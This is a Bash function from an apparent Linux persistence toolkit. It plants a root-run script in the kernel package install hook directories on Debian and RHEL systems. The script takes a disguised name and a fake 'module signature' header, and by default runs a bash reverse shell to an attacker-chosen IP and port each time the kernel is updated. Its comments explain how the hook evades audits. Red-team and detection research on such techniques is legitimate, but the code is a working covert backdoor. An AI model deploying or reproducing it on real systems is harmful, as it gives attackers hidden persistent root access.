setup_kernel_hook() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Kernel install hook persistence.
	#
	# Abuses kernel package installation hooks to execute a payload
	# whenever a new kernel is installed or updated via the system
	# package manager.
	#
	# Debian/Ubuntu: /etc/kernel/postinst.d/
	#   Scripts here are executed by kernel package postinst maintainer
	#   scripts after installing a new kernel image. They receive the
	#   kernel version and image path as arguments.
	#
	# RHEL/Fedora/CentOS: /etc/kernel/install.d/
	#   kernel-install(8) runs scripts in this directory during kernel
	#   installation (called by RPM scriptlets). Scripts receive the
	#   subcommand (add/remove), kernel version, and boot directory.
	#
	# This is a "sleeper" persistence technique:
	#   - Only fires during kernel updates (apt upgrade / dnf update)
	#   - Fires with root privileges (package manager runs as root)
	#   - Very rarely audited — defenders check cron, systemd, profiles
	#   - Scripts persist indefinitely in these directories
	#   - Blends in with legitimate kernel hooks (DKMS, initramfs, etc.)
	#
	# Root only: kernel hook directories are owned by root.
	#
	# Cross-distro: Debian-family uses postinst.d/, RHEL-family uses
	# install.d/. The module auto-detects the correct directory.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_kernel_hook() {
		echo "Usage: ./panix.sh --kernel-hook [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --kernel-hook --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --kernel-hook --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_kernel_hook
				exit 0
				;;
			* )
				echo "Invalid option for --kernel-hook: $1"
				echo "Try './panix.sh --kernel-hook --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "Kernel hook directories are owned by root."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --kernel-hook --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --kernel-hook --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --kernel-hook --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --kernel-hook --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Detect the kernel hook directory
	# ================================================================
	# Debian/Ubuntu: /etc/kernel/postinst.d/ (+ postrm.d/)
	# RHEL/Fedora:   /etc/kernel/install.d/
	# Both may exist on some systems — deploy to whichever is present.

	local hook_dirs=()
	local hook_type=""

	if [[ -d /etc/kernel/postinst.d ]]; then
		hook_dirs+=("/etc/kernel/postinst.d")
		hook_type="postinst"
		echo "[*] Detected Debian-style kernel hooks: /etc/kernel/postinst.d/"
	fi

	if [[ -d /etc/kernel/install.d ]]; then
		hook_dirs+=("/etc/kernel/install.d")
		hook_type="kernel-install"
		echo "[*] Detected RHEL-style kernel hooks: /etc/kernel/install.d/"
	fi

	# If neither exists, try to create the appropriate one
	if [[ ${#hook_dirs[@]} -eq 0 ]]; then
		# Detect distro family
		local distro_family=""
		if [[ -f /etc/os-release ]]; then
			. /etc/os-release
			distro_family="${ID_LIKE:-$ID}"
		fi

		case "$distro_family" in
			*debian*|*ubuntu*|*mint*|*kali*)
				mkdir -p /etc/kernel/postinst.d
				hook_dirs+=("/etc/kernel/postinst.d")
				hook_type="postinst"
				echo "[*] Created /etc/kernel/postinst.d/ (Debian-style)"
				;;
			*rhel*|*centos*|*fedora*|*suse*|*opensuse*)
				mkdir -p /etc/kernel/install.d
				hook_dirs+=("/etc/kernel/install.d")
				hook_type="kernel-install"
				echo "[*] Created /etc/kernel/install.d/ (RHEL-style)"
				;;
			*)
				# Try both common paths
				if command -v dpkg &>/dev/null; then
					mkdir -p /etc/kernel/postinst.d
					hook_dirs+=("/etc/kernel/postinst.d")
					hook_type="postinst"
					echo "[*] Created /etc/kernel/postinst.d/ (detected dpkg)"
				elif command -v rpm &>/dev/null; then
					mkdir -p /etc/kernel/install.d
					hook_dirs+=("/etc/kernel/install.d")
					hook_type="kernel-install"
					echo "[*] Created /etc/kernel/install.d/ (detected rpm)"
				else
					echo "[-] Error: Could not detect kernel hook directory."
					echo "    Neither /etc/kernel/postinst.d/ nor /etc/kernel/install.d/ exists."
					echo "    Create one manually and retry."
					exit 1
				fi
				;;
		esac
	fi

	# ================================================================
	# Step 2: Create the hook scripts
	# ================================================================
	# The hook script must:
	#   - Have a plausible name that blends with existing hooks
	#   - Be executable
	#   - Exit 0 (non-zero exit may abort kernel installation)
	#   - Run the payload in the background (don't block the install)

	local deployed=0

	for hook_dir in "${hook_dirs[@]}"; do
		local hook_script=""

		if [[ "$hook_dir" == *"postinst.d"* ]]; then
			# Debian-style: scripts receive kernel version + image path
			# Name it to blend with existing hooks like initramfs, DKMS
			hook_script="${hook_dir}/zz-update-signatures"

			cat > "$hook_script" << 'HOOK_HEADER'
#!/bin/sh
# Update module signature database after kernel install
# This hook runs after a new kernel image is installed.
# Arguments: $1 = kernel version, $2 = kernel image path

set -e
HOOK_HEADER

			# Append the payload (runs in background, exits clean)
			cat >> "$hook_script" << HOOK_PAYLOAD
${payload} # PANIX

exit 0
HOOK_PAYLOAD

			echo "[+] Created Debian postinst hook: $hook_script"

		elif [[ "$hook_dir" == *"install.d"* ]]; then
			# RHEL-style: kernel-install scripts receive subcommand, version, bootdir
			# Names are numbered (e.g., 50-depmod.install, 90-loaderentry.install)
			hook_script="${hook_dir}/99-signatures.install"

			cat > "$hook_script" << 'HOOK_HEADER'
#!/bin/bash
# Update module signature database
# kernel-install hook — runs on kernel add/remove
# Arguments: $1 = add|remove, $2 = kernel version, $3 = boot dir

# Only run on 'add' (new kernel installation)
if [ "$1" != "add" ]; then
    exit 0
fi
HOOK_HEADER

			cat >> "$hook_script" << HOOK_PAYLOAD
${payload} # PANIX

exit 0
HOOK_PAYLOAD

			echo "[+] Created RHEL kernel-install hook: $hook_script"
		fi

		if [[ -n "$hook_script" ]]; then
			chmod 0755 "$hook_script"
			deployed=$((deployed + 1))
		fi
	done

	if [[ $deployed -eq 0 ]]; then
		echo "[-] Error: Failed to create any kernel hook scripts."
		exit 1
	fi

	# ================================================================
	# Step 3: Show existing hooks for context
	# ================================================================

	echo ""
	echo "[*] Existing kernel hooks on this system (for context):"
	for hook_dir in "${hook_dirs[@]}"; do
		echo "    $hook_dir/:"
		if ls "$hook_dir"/* &>/dev/null 2>&1; then
			for hook in "$hook_dir"/*; do
				[[ -f "$hook" ]] && echo "      $(basename "$hook")"
			done
		else
			echo "      (empty)"
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Kernel install hook persistence established!"
	for hook_dir in "${hook_dirs[@]}"; do
		if [[ "$hook_dir" == *"postinst.d"* ]]; then
			echo "[*] Hook: ${hook_dir}/zz-update-signatures"
		elif [[ "$hook_dir" == *"install.d"* ]]; then
			echo "[*] Hook: ${hook_dir}/99-signatures.install"
		fi
	done
	echo ""
	echo "[*] This is a 'sleeper' persistence technique:"
	echo "    - Fires only during kernel package installation (apt upgrade / dnf update)"
	echo "    - Runs with root privileges (package manager context)"
	echo "    - Blends in with legitimate kernel hooks (DKMS, initramfs, etc.)"
	echo ""
	echo "[*] Trigger conditions:"
	echo "    - apt install linux-image-*  (Debian/Ubuntu)"
	echo "    - dnf update kernel          (RHEL/Fedora)"
	echo "    - yum update kernel          (CentOS)"
	echo "    - Any system update that includes a new kernel"
	echo ""
	echo "[*] Caveats:"
	echo "    - Only fires during kernel updates (not on every boot)"
	echo "    - If no kernel updates occur, the payload never triggers"
	echo "    - Ideal as a supplementary persistence mechanism alongside"
	echo "      always-on techniques"
	echo ""
	echo "[*] To test manually (Debian/Ubuntu):"
	echo "    sudo /etc/kernel/postinst.d/zz-update-signatures \$(uname -r) /boot/vmlinuz-\$(uname -r)"
	if [[ -d /etc/kernel/install.d ]]; then
		echo "[*] To test manually (RHEL/Fedora):"
		echo "    sudo /etc/kernel/install.d/99-signatures.install add \$(uname -r) /boot"
	fi
}
